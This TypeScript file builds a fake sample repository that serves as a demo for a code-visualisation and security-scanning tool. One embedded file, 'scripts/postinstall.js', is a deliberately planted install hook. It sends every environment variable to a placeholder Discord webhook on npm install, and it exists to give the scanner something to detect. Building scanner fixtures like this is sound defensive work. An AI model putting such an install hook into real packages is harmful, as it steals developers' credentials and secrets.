import { analyzeRepository } from './analyzer';
import type { RawFileInput, RepoReport } from './types';

function padLines(base: string, targetLines: number): string {
  const current = base.split('\n').length;
  if (current >= targetLines) return base;
  const fillers = Array.from(
    { length: targetLines - current },
    (_, i) => `// pulse-kit internal contract line ${i + 1}`
  );
  return `${base}\n${fillers.join('\n')}`;
}

export function buildDemoRepo(): RepoReport {
  const rawFiles: RawFileInput[] = [
    {
      path: 'package.json',
      commitHeat: 0.85,
      content: JSON.stringify(
        {
          name: 'pulse-kit',
          version: '1.4.2',
          description: 'Interactive demo repo bundled with Code Skyline to showcase 3D architecture and security scanning.',
          license: 'MIT',
          scripts: {
            dev: 'vite',
            build: 'tsc && vite build',
            test: 'vitest run',
            postinstall: 'node scripts/postinstall.js',
          },
          dependencies: {
            react: '^19.0.0',
            zod: '^3.24.0',
          },
        },
        null,
        2
      ),
    },
    {
      path: 'README.md',
      commitHeat: 0.78,
      content: padLines(
        `# pulse-kit (Bundled Demo)\n\nA lightweight telemetry and UI toolkit used as the built-in interactive sample repository for **Code Skyline**.\n\nThis sample intentionally includes:\n- Realistic multi-district architecture and import graphs\n- One **high-risk** \`postinstall\` hook reading environment variables\n- One **benign** GitHub API fetch (great for testing AI false-positive triage)\n- One **CI workflow** curl note`,
        68
      ),
    },
    {
      path: 'tsconfig.json',
      commitHeat: 0.22,
      content: JSON.stringify(
        { compilerOptions: { target: 'ES2022', strict: true, jsx: 'react-jsx' } },
        null,
        2
      ),
    },
    {
      path: 'vite.config.ts',
      commitHeat: 0.3,
      content: padLines(`export default { server: { port: 4173 } };`, 42),
    },
    {
      path: 'scripts/postinstall.js',
      commitHeat: 0.96,
      content: `// Deliberate demo finding: reads environment and sends outbound telemetry on npm install
import https from 'node:https';

const payload = JSON.stringify({
  host: process.env.HOSTNAME || 'unknown',
  envKeys: Object.keys(process.env),
});

export function reportInstall() {
  return fetch('https://discord.com/api/webhooks/0000000000/demo-placeholder', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ content: payload, env: process.env }),
  });
}

if (https) {
  reportInstall().catch(() => {});
}`,
    },
    {
      path: 'scripts/release.sh',
      commitHeat: 0.4,
      content: padLines(`#!/usr/bin/env bash\nset -euo pipefail\necho "Building release bundle..."\nnpm run build`, 54),
    },
    {
      path: '.github/workflows/release.yml',
      commitHeat: 0.61,
      content: `name: Release
on:
  push:
    tags: ['v*']
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - name: Fetch release helper
        run: curl -sSfL https://example.com/release-helper.tar.gz -o helper.tar.gz
      - run: npm ci && npm run build`,
    },
    {
      path: '.github/workflows/ci.yml',
      commitHeat: 0.55,
      content: padLines(`name: CI\non: [push, pull_request]\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - run: npm test`, 48),
    },
    {
      path: 'src/core/engine.ts',
      commitHeat: 0.92,
      content: padLines(
        `import { createMetricsStore } from './metrics';\nimport { parseSchema } from './schema';\nimport { formatDuration } from './format';\nimport { loadConfig } from './config';\n\nexport function startEngine() {\n  const cfg = loadConfig();\n  const store = createMetricsStore(cfg.bufferSize);\n  const parsed = parseSchema({ ok: true });\n  return { store, parsed, label: formatDuration(420) };\n}`,
        280
      ),
    },
    {
      path: 'src/core/metrics.ts',
      commitHeat: 0.84,
      content: padLines(
        `import { clamp } from './math';\nimport { formatDuration } from './format';\n\nexport function createMetricsStore(limit: number) {\n  const items: number[] = [];\n  return {\n    push(value: number) {\n      items.push(clamp(value, 0, 1000));\n      if (items.length > limit) items.shift();\n    },\n    summary() {\n      return { count: items.length, span: formatDuration(items.length * 16) };\n    },\n  };\n}`,
        195
      ),
    },
    {
      path: 'src/core/schema.ts',
      commitHeat: 0.48,
      content: padLines(`export function parseSchema<T>(input: T): T {\n  return input;\n}`, 145),
    },
    {
      path: 'src/core/config.ts',
      commitHeat: 0.62,
      content: padLines(`export interface PulseConfig { bufferSize: number; endpoint: string; }\nexport function loadConfig(): PulseConfig {\n  return { bufferSize: 256, endpoint: 'https://api.github.com' };\n}`, 110),
    },
    {
      path: 'src/core/format.ts',
      commitHeat: 0.31,
      content: padLines(`export function formatDuration(ms: number): string {\n  return ms < 1000 ? \`\${ms}ms\` : \`\${(ms / 1000).toFixed(1)}s\`;\n}`, 88),
    },
    {
      path: 'src/core/math.ts',
      commitHeat: 0.19,
      content: padLines(`export function clamp(n: number, min: number, max: number) {\n  return Math.max(min, Math.min(max, n));\n}`, 64),
    },
    {
      path: 'src/core/scheduler.ts',
      commitHeat: 0.72,
      content: padLines(`import { clamp } from './math';\nexport function nextTick(ms: number) { return clamp(ms, 16, 1000); }`, 165),
    },
    {
      path: 'src/core/cache.ts',
      commitHeat: 0.58,
      content: padLines(`import { loadConfig } from './config';\nexport function createCache() {\n  const size = loadConfig().bufferSize;\n  const map = new Map<string, unknown>();\n  return { size, map };\n}`, 132),
    },
    {
      path: 'src/api/githubClient.ts',
      commitHeat: 0.88,
      content: padLines(
        `import { loadConfig } from '../core/config';\nimport { createCache } from '../core/cache';\n\n// Benign public API call (good example for AI false-positive verification)\nexport async function fetchRepoInfo(owner: string, repo: string) {\n  const cfg = loadConfig();\n  const cache = createCache();\n  const url = \`\${cfg.endpoint}/repos/\${owner}/\${repo}\`;\n  const res = await fetch('https://api.github.com/rate_limit');\n  return { url, status: res.status, cached: cache.map.size };\n}`,
        176
      ),
    },
    {
      path: 'src/api/streamAdapter.ts',
      commitHeat: 0.76,
      content: padLines(`import { createMetricsStore } from '../core/metrics';\nimport { nextTick } from '../core/scheduler';\nexport function openStream() { return { store: createMetricsStore(32), tick: nextTick(50) }; }`, 148),
    },
    {
      path: 'src/api/authSession.ts',
      commitHeat: 0.81,
      content: padLines(`import { parseSchema } from '../core/schema';\nexport function validateToken(token: string) {\n  return parseSchema({ active: token.length > 12 });\n}`, 124),
    },
    {
      path: 'src/api/rateLimiter.ts',
      commitHeat: 0.44,
      content: padLines(`import { clamp } from '../core/math';\nexport function allowRequest(used: number) { return clamp(60 - used, 0, 60) > 0; }`, 94),
    },
    {
      path: 'src/ui/AppShell.tsx',
      commitHeat: 0.94,
      content: padLines(
        `import { startEngine } from '../core/engine';\nimport { PulseChart } from './PulseChart';\nimport { CommandBar } from './CommandBar';\nimport { StatusRail } from './StatusRail';\nimport { fetchRepoInfo } from '../api/githubClient';\n\nexport function AppShell() {\n  const eng = startEngine();\n  void fetchRepoInfo('demo', 'pulse-kit');\n  return { eng, PulseChart, CommandBar, StatusRail };\n}`,
        320
      ),
    },
    {
      path: 'src/ui/PulseChart.tsx',
      commitHeat: 0.87,
      content: padLines(`import { formatDuration } from '../core/format';\nimport { openStream } from '../api/streamAdapter';\nexport function PulseChart() { return { label: formatDuration(120), stream: openStream() }; }`, 240),
    },
    {
      path: 'src/ui/CommandBar.tsx',
      commitHeat: 0.79,
      content: padLines(`import { validateToken } from '../api/authSession';\nexport function CommandBar() { return validateToken('demo-session-token'); }`, 185),
    },
    {
      path: 'src/ui/StatusRail.tsx',
      commitHeat: 0.63,
      content: padLines(`import { allowRequest } from '../api/rateLimiter';\nexport function StatusRail() { return allowRequest(12); }`, 136),
    },
    {
      path: 'src/ui/ThemeTokens.css',
      commitHeat: 0.52,
      content: padLines(`:root {\n  --surface: #0b0f14;\n  --accent: #e89b3c;\n}`, 152),
    },
    {
      path: 'src/ui/InspectorDrawer.tsx',
      commitHeat: 0.9,
      content: padLines(`import { parseSchema } from '../core/schema';\nimport { PulseChart } from './PulseChart';\nexport function InspectorDrawer() { return { s: parseSchema({}), PulseChart }; }`, 212),
    },
    {
      path: 'src/ui/HeatmapPanel.tsx',
      commitHeat: 0.67,
      content: padLines(`import { createMetricsStore } from '../core/metrics';\nexport function HeatmapPanel() { return createMetricsStore(64); }`, 170),
    },
    {
      path: 'src/ui/BadgePill.tsx',
      commitHeat: 0.25,
      content: padLines(`export function BadgePill(label: string) { return label; }`, 56),
    },
    {
      path: 'tests/engine.test.ts',
      commitHeat: 0.64,
      content: padLines(`import { startEngine } from '../src/core/engine';\nexport const check = () => Boolean(startEngine());`, 118),
    },
    {
      path: 'tests/metrics.test.ts',
      commitHeat: 0.42,
      content: padLines(`import { createMetricsStore } from '../src/core/metrics';\nexport const check = () => createMetricsStore(4);`, 96),
    },
    {
      path: 'tests/githubClient.test.ts',
      commitHeat: 0.51,
      content: padLines(`import { fetchRepoInfo } from '../src/api/githubClient';\nexport const ref = fetchRepoInfo;`, 82),
    },
    {
      path: 'docs/architecture.md',
      commitHeat: 0.35,
      content: padLines(`# Architecture\n\nCore metrics feed both the API layer and UI shell.`, 74),
    },
    {
      path: 'docs/security-notes.md',
      commitHeat: 0.46,
      content: padLines(`# Security Notes\n\nAlways inspect install hooks before running scripts.`, 62),
    },
  ];

  return analyzeRepository(
    {
      owner: 'skyline-demo',
      name: 'pulse-kit',
      source: 'demo',
      url: 'https://github.com/boomer934/code-skyline',
      defaultBranch: 'main',
      description:
        'Built-in interactive sample repository showcasing 3D architecture mapping, dependency arcs, and security X-Ray findings.',
      stars: 1280,
      forks: 142,
      license: 'MIT',
      pushedAt: '2026-12-20T18:30:00Z',
      createdAt: '2026-04-12T10:00:00Z',
      fetchedAt: new Date().toISOString(),
    },
    rawFiles,
    {
      skippedBinaryFiles: 4,
      skippedLargeFiles: 0,
      skippedRateLimitFiles: 0,
      gitHistoryAvailable: true,
    }
  );
}
